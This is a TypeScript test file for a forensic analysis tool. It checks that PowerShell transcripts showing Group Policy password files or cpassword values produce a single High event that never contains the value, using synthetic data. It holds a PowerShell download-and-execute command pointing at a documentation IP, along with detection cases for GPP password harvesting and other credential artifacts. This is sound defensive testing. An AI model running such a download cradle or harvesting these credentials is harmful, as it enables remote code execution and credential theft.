import { describe, it, expect } from "vitest";
import { readFileSync } from "node:fs";
import { fileURLToPath } from "node:url";
import { redactSecretText } from "../../src/analysis/anonSecrets.js";
import { COLLECTOR_RUN_NOTE } from "../../src/analysis/collectionTimeRows.js";
import { showsGroupPolicyPassword } from "../../src/analysis/groupPolicyPassword.js";
import { parsePsTranscript } from "../../src/analysis/psTranscriptImport.js";
import { applySeverityFloor } from "../../src/analysis/severityFloor.js";
import type { ForensicEvent } from "../../src/analysis/stateTypes.js";
import { applyToForensicEvent, runTagger } from "../../src/analysis/tagger.js";
import { compileText } from "../../src/analysis/taggerStore.js";
import { fakePemBase64 } from "../helpers/printedSecretSamples.js";

// #4187: a Group Policy password file, or the encrypted value in one, is reported wherever it stands in a
// transcript's output, by one High event that never holds the value. Real importer and real rules,
// synthetic data only; the value is built at run time.

const RULES = compileText(
  readFileSync(fileURLToPath(new URL("../../data/tags.yaml", import.meta.url)), "utf8"),
);
const NAME = "PowerShell_transcript.WS01.AbCdEf12.20990102030405.txt";
const SEP = "**********************";
const NOTE = "Group Policy passwords in this transcript have their own event";
const SAVED_NOTE = "Saved-password files listed in this transcript have their own event";
const KEY_NOTE = "A Kubernetes client key printed in this transcript has its own event";
const SHOWS = "PowerShell transcript shows a Group Policy password";
const LISTS = "PowerShell transcript lists Group Policy password files";
const USER = "EXAMPLE\\alice";
const value = (n = 1) => Buffer.from(`synthetic-not-real-value-${n}`).toString("base64").replace(/=+$/, "");
const POLICY = "Policies\\{11111111-2222-3333-4444-555555555555}\\Machine\\Preferences";
const SYSVOL = "\\\\corp.example\\SYSVOL\\corp.example";
const GROUPS = `${SYSVOL}\\${POLICY}\\Groups\\Groups.xml`;
const DRIVES = `${SYSVOL}\\${POLICY}\\Drives\\Drives.xml`;
const DC_GROUPS = `C:\\Windows\\SYSVOL\\domain\\${POLICY}\\Groups\\Groups.xml`;
const xml = (v: string) => `<Properties action="U" userName="svc_synth" cpassword="${v}" />`;
const MANY = Array.from({ length: 2500 }, (_, i) => `printed line ${i}`);
const DOWNLOAD = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1')";

const session = (printed: string[], typed = ["Get-Thing"], user = USER): string[] => [
  SEP,
  "Windows PowerShell transcript start",
  "Start time: 20990102030405",
  ...(user ? [`Username: ${user}`] : []),
  "Machine: WS01 (Microsoft Windows NT 10.0.19045.0)",
  "Host Application: powershell.exe",
  "Process ID: 4242",
  SEP,
  ...typed.flatMap((command) => [SEP, "Command start time: 20990102031000", SEP, `PS>${command}`]),
  ...printed,
];
const parseFile = (lines: string[], opts = {}, name = NAME) =>
  parsePsTranscript(lines.join("\r\n"), name, opts).events;
const row = (RawData: string, name = NAME) =>
  JSON.stringify({
    TimeGenerated: "2099-01-02T03:10:00Z",
    Computer: "ws01.example.test",
    FilePath: `C:\\Transcripts\\${name}`,
    RawData,
  });
const parseRows = (lines: string[], name = NAME) =>
  parsePsTranscript(lines.map((l) => row(l, name)).join("\n"), "x.jsonl").events;

type Row = ReturnType<typeof parseFile>[number];
const isOutput = (e: Row) => e.description.startsWith("PowerShell transcript output");
const reports = (events: Row[]) =>
  events.filter((e) => e.description.startsWith(SHOWS) || e.description.startsWith(LISTS));
/** The rows above Info once the tag rules ran, with the tags and rules they got. */
const graded = (events: Row[]) =>
  events
    .map((e, i) => {
      const event = {
        ...e,
        id: `e${i}`,
        relatedFindingIds: [],
        sourceScreenshots: [],
      } as unknown as ForensicEvent;
      const tagged = runTagger([event], RULES).perEvent[0];
      return {
        event: tagged ? applyToForensicEvent(event, tagged) : event,
        tags: tagged?.tags ?? [],
        ruleIds: tagged?.ruleIds ?? [],
      };
    })
    .filter((r) => r.event.severity !== "Info");

const expectOneReport = (events: Row[], description: string) => {
  const rows = graded(events);
  expect(rows.map((r) => [r.event.severity, r.event.mitreTechniques])).toEqual([["High", ["T1552.006"]]]);
  expect(rows[0].event.description).toBe(description);
  expect(rows[0].tags).toEqual(expect.arrayContaining(["gpp-password", "credential-access"]));
  expect(JSON.stringify(rows[0].event)).not.toContain(value());
};

describe("#4187 a Group Policy password in transcript output", () => {
  const psJson = JSON.stringify({ FullName: GROUPS, cpassword: value() });
  const shapes: Array<[string, string[], string]> = [
    ["the file's text", [xml(value())], `${SHOWS} [${USER}]`],
    ["a path, then the file's text", [`FILE ${GROUPS}`, xml(value())], `${SHOWS} [${USER}]: ${GROUPS}`],
    ["a path alone", [GROUPS], `${LISTS} [${USER}]: ${GROUPS}`],
    ["a path in lower case", [GROUPS.toLowerCase()], `${LISTS} [${USER}]: ${GROUPS.toLowerCase()}`],
    [
      "a password tool's list",
      [`Cpassword : ${value()}`, `File      : ${GROUPS}`],
      `${SHOWS} [${USER}]: ${GROUPS}`,
    ],
    ["findstr", [`${GROUPS}:${xml(value())}`], `${SHOWS} [${USER}]: ${GROUPS}`],
    ["the path provider's form", [`PSPath : Core\\FileSystem::${GROUPS}`], `${LISTS} [${USER}]: ${GROUPS}`],
    ["JSON", [psJson], `${SHOWS} [${USER}]: ${GROUPS}`],
    ["JSON inside JSON", [JSON.stringify({ out: psJson })], `${SHOWS} [${USER}]: ${GROUPS}`],
    ["the file's text in JSON", [JSON.stringify({ text: xml(value()) })], `${SHOWS} [${USER}]`],
    ["the domain controller's own path", [DC_GROUPS], `${LISTS} [${USER}]: ${DC_GROUPS}`],
    ["an emptied value beside its path", [`${GROUPS}:${xml("")}`], `${LISTS} [${USER}]: ${GROUPS}`],
    ["two paths on one line", [`${GROUPS} ${DRIVES}`], `${LISTS} [${USER}]: ${GROUPS} (+1 more file)`],
    [
      "a path after another share's",
      [`${SYSVOL}\\scripts\\logon.bat ${GROUPS}`],
      `${LISTS} [${USER}]: ${GROUPS}`,
    ],
  ];
  it.each(shapes)("is one High event: %s", (_name, lines, description) => {
    expectOneReport(parseFile(session(["first line", ...lines])), description);
    expectOneReport(parseRows(session(["first line", ...lines])), description);
  });

  it("is reported after the kept output lines, in both input forms", () => {
    for (const [lines, description] of [
      [[xml(value())], `${SHOWS} [${USER}]`],
      [[GROUPS], `${LISTS} [${USER}]: ${GROUPS}`],
    ] as const)
      for (const events of [
        parseFile(session([...MANY, ...lines])),
        parseRows(session([...MANY, ...lines])),
      ]) {
        expect(events.some((e) => isOutput(e) && e.message?.includes(lines[0]))).toBe(false);
        expectOneReport(events, description);
      }
  });

  it("is reported at the end of a line that is too long to keep", () => {
    const others = Array.from({ length: 400 }, (_, i) => `C:\\Users\\alice\\Documents\\note-${i}.txt`);
    expectOneReport(
      parseFile(session([JSON.stringify([...others, GROUPS])])),
      `${LISTS} [${USER}]: ${GROUPS}`,
    );
  });

  it("is reported when the event limit leaves no room for output", () => {
    const events = parseFile(session([GROUPS]), { maxEvents: 2 });
    expect(events.filter(isOutput)).toEqual([]);
    expect(reports(events)).toHaveLength(1);
  });

  it("is reported when a minimum severity drops the output rows", () => {
    const kept = applySeverityFloor(parseFile(session([GROUPS], [DOWNLOAD])), "Medium");
    expect(kept.filter(isOutput)).toEqual([]);
    expect(reports(kept)).toHaveLength(1);
  });

  it("is one event for several files and values, with the counts and no value", () => {
    const lines = [GROUPS, xml(value(1)), xml(value(2)), DRIVES, xml(value(1)), GROUPS.toUpperCase()];
    const [event, ...more] = reports(parseFile(session(lines)));
    expect(more).toEqual([]);
    expect(event.description).toBe(`${SHOWS} [${USER}]: ${GROUPS} (+1 more file)`);
    expect(event.message).toContain("2 different values");
    expect(event.message).toContain("not shown here");
    expect(event.message).toContain(`\n${GROUPS}\n${DRIVES}\n`);
    for (const n of [1, 2]) expect(JSON.stringify(event)).not.toContain(value(n));
  });

  it("gets its tags on a computer whose name looks like a file-listing artifact", () => {
    const name = NAME.replace("WS01", "USNYDC01"); // "usn" in a collection's name is a change-journal listing
    const lines = session([GROUPS]);
    for (const [text, file] of [
      [lines.join("\r\n"), name],
      [lines.map((l) => row(l, name)).join("\n"), "x.jsonl"],
    ])
      expectOneReport(parsePsTranscript(text, file).events, `${LISTS} [${USER}]: ${GROUPS}`);
  });

  it("says that no password was seen when only files are listed", () => {
    const [event] = reports(parseFile(session([GROUPS])));
    expect(event.message).toMatch(/can hold a password.*none was seen/);
  });

  it("names the first 20 files and counts the rest", () => {
    const paths = Array.from({ length: 23 }, (_, i) => GROUPS.replace("1111", String(1000 + i)));
    const [event] = reports(parseFile(session(paths)));
    expect(event.description).toMatch(/\(\+22 more files\)$/);
    expect(event.message?.match(/Groups\.xml/g)).toHaveLength(20);
    expect(event.message).toContain("Further files: 3");
  });

  it("takes the time of its own line, not of the first output", () => {
    const later = [SEP, "Command start time: 20990102050000", SEP, "PS>Get-Other", GROUPS];
    const [event] = reports(parseFile(session(["first line", ...later])));
    expect(event.timestamp).toBe("2099-01-02T05:00:00Z");
  });

  it("is one row with a count when two transcripts of an export show the same files", () => {
    const lines = session([GROUPS, xml(value())]);
    const rows = [NAME, NAME.replace("AbCdEf12", "GhIjKl34")].flatMap((n) => lines.map((l) => row(l, n)));
    const found = reports(parsePsTranscript(rows.join("\n"), "x.jsonl").events);
    expect(found.map((e) => e.count)).toEqual([2]);
  });

  it("notes it only on the output rows that show it, and leaves their description alone", () => {
    const long = Array.from({ length: 300 }, (_, i) => `${"word ".repeat(12)}${i}`);
    const events = parseFile(session(["files:", GROUPS, xml(value()), ...long]));
    expectOneReport(events, `${SHOWS} [${USER}]: ${GROUPS}`); // the rules see the note: no second row
    const rows = events.filter(isOutput);
    expect(rows.length).toBeGreaterThan(1);
    expect(rows.map((e) => e.message?.includes(`\n${NOTE}\n`))).toEqual(rows.map((_, i) => i === 0));
    expect(rows[0].description).toMatch(
      /^PowerShell transcript output \[EXAMPLE\\alice\]: files: \(\+\d+ more/,
    );
  });

  it("carries all three notes when one row also holds the other two", () => {
    const key = `client-key-data: ${fakePemBase64("EC PRIVATE KEY")}`;
    const saved = `C:\\Users\\alice\\AppData\\Local\\Microsoft\\Credentials\\${"0123456789ABCDEF".repeat(2)}`;
    const events = parseFile(session([key, saved, GROUPS]));
    expect(events.filter(isOutput)[0].message).toContain(`\n${KEY_NOTE}\n${SAVED_NOTE}\n${NOTE}\n`);
    expect(
      graded(events)
        .map((r) => r.event.severity)
        .sort(),
    ).toEqual(["High", "High", "Medium"]);
  });

  it("keeps the collection-tool note last", () => {
    const typed = ["Import-Module Microsoft-Extractor-Suite", "Get-UALAll"];
    const events = parseFile(session([GROUPS], typed));
    const [output] = events.filter(isOutput);
    expect(output.message).toContain(`\n${NOTE}\n`);
    for (const e of [output, reports(events)[0]])
      expect(e.message?.endsWith(`\n${COLLECTOR_RUN_NOTE}`)).toBe(true);
  });

  it("reaches the AI unchanged by the secret masking, with and without a user", () => {
    for (const lines of [[GROUPS], [xml(value())], [GROUPS, DRIVES, xml(value(1)), xml(value(2))]])
      for (const user of [USER, ""]) {
        const [event] = reports(parseFile(session(lines, ["Get-Thing"], user)));
        for (const text of [event.description, event.message ?? "", `x\n${NOTE}\n`])
          expect(redactSecretText(text)).toBe(text);
      }
    const [event] = reports(parseFile(session([GROUPS, xml(value())], ["Get-Thing"], "")));
    expect(event.description).toBe(`${SHOWS} (not shown): ${GROUPS}`);
  });

  it("leaves an early row that only names the password tool to the older rule", () => {
    const events = parseFile(session(["The term 'Get-GPPPassword' is not recognized"]));
    expect(reports(events)).toEqual([]);
    expect(graded(events).map((r) => [r.event.severity, r.ruleIds])).toEqual([["High", ["gpp_cpassword"]]]);
  });

  it.each([
    ["an emptied value alone", [xml("")]],
    ["a masked value", [xml("*")]],
    ["Groups.xml outside SYSVOL", ["C:\\backup\\Policies\\Groups.xml"]],
    ["another file of a policy", [`${SYSVOL}\\Policies\\{11111111-2222-3333-4444-555555555555}\\GPT.INI`]],
    ["a file under scripts", [`${SYSVOL}\\scripts\\Groups.xml`]],
    [
      "a policy folder, then Groups.xml on another share",
      [`${SYSVOL}\\Policies\\{1}\\GPT.INI \\\\fs01\\backup\\Groups.xml`],
    ],
    ["script source that names the attribute", ["$cpassword = $node.Properties.cpassword", "cpassword: "]],
  ])("gives no event: %s", (_name, lines) => {
    const events = parseFile(session(lines));
    expect(reports(events)).toEqual([]);
    expect(events.some((e) => e.message?.includes(NOTE))).toBe(false);
    for (const line of lines) expect(showsGroupPolicyPassword(line)).toBe(false);
  });

  it("knows each line that shows a file or a value, also inside a longer text", () => {
    for (const line of [GROUPS, DC_GROUPS, xml(value()), `cpassword : ${value()}`, psJson]) {
      expect(showsGroupPolicyPassword(line)).toBe(true);
      expect(showsGroupPolicyPassword(`before\n${line}\nafter`)).toBe(true);
    }
    expect(showsGroupPolicyPassword(`${SYSVOL}\\Policies\\{1}\nGroups\\Groups.xml`)).toBe(false);
  });

  it("reads a long run of near misses quickly", () => {
    const near = [
      `${"\\sysvol\\policies".repeat(8000)}\\groups.xm \\groups.xml`,
      `${"\\sysvol\\a".repeat(12_000)} \\groups.xml`,
      "\\".repeat(100_000) + "\\groups.xml",
      "\\groups.xml".repeat(10_000),
      "cpassword".repeat(12_000),
      `cpassword${" ".repeat(100_000)}`,
      `cpassword=${"\\".repeat(100_000)}`,
    ];
    const start = Date.now();
    parseFile(session(near));
    expect(Date.now() - start).toBeLessThan(5000);
  });
});

// #4195: a transcript's source name is its file name, which holds the computer's name and random letters.
// Letters such as "usn" or "usb" in it say nothing about where the row came from.
describe("#4195 a transcript file name is not the name of a collection", () => {
  const named = (host: string) => NAME.replace("WS01", host);
  const forms = (lines: string[], name: string) => [parseFile(lines, {}, name), parseRows(lines, name)];
  const READ = session(["Access is denied"], [`Get-Content ${GROUPS}`]);
  const expectCommandHigh = (events: Row[]) => {
    const rows = graded(events);
    expect(rows.map((r) => [r.event.severity, r.ruleIds])).toEqual([["High", ["gpp_sysvol_password_file"]]]);
    expect(rows[0].event.description).toBe(`PowerShell transcript command [${USER}]: Get-Content ${GROUPS}`);
    expect(rows[0].tags).toContain("gpp-password");
  };

  it.each([
    ["an ordinary name", NAME],
    ['a computer name with "usn"', named("AUSNSW01")],
    ['a computer name with "glob"', named("GLOBEX-WS1")],
    ['random letters with "usn"', NAME.replace("AbCdEf12", "aUsnEf12")],
  ])("reports a typed read of a policy file that the output does not show: %s", (_name, file) => {
    for (const events of forms(READ, file)) expectCommandHigh(events);
  });

  it("reports it for a transcript saved under a name of its own", () => {
    expectCommandHigh(parseFile(READ, {}, "AUSNSW01_session.log"));
  });

  it('leaves ordinary commands ungraded on a computer whose name holds "usb"', () => {
    for (const events of forms(session(["Monday"], ["Get-Date"]), named("AUSBNE-WS01"))) {
      expect(events.length).toBeGreaterThan(1);
      expect(graded(events)).toEqual([]);
    }
  });

  it("still marks a transcript that prints a USB storage key", () => {
    const printed = ["HKLM\\SYSTEM\\CurrentControlSet\\Enum\\USBSTOR\\Disk&Ven_Synth"];
    for (const events of forms(session(printed), NAME))
      expect(graded(events).map((r) => [r.event.severity, r.ruleIds])).toEqual([
        ["Low", ["removable_media_mount"]],
      ]);
  });
});
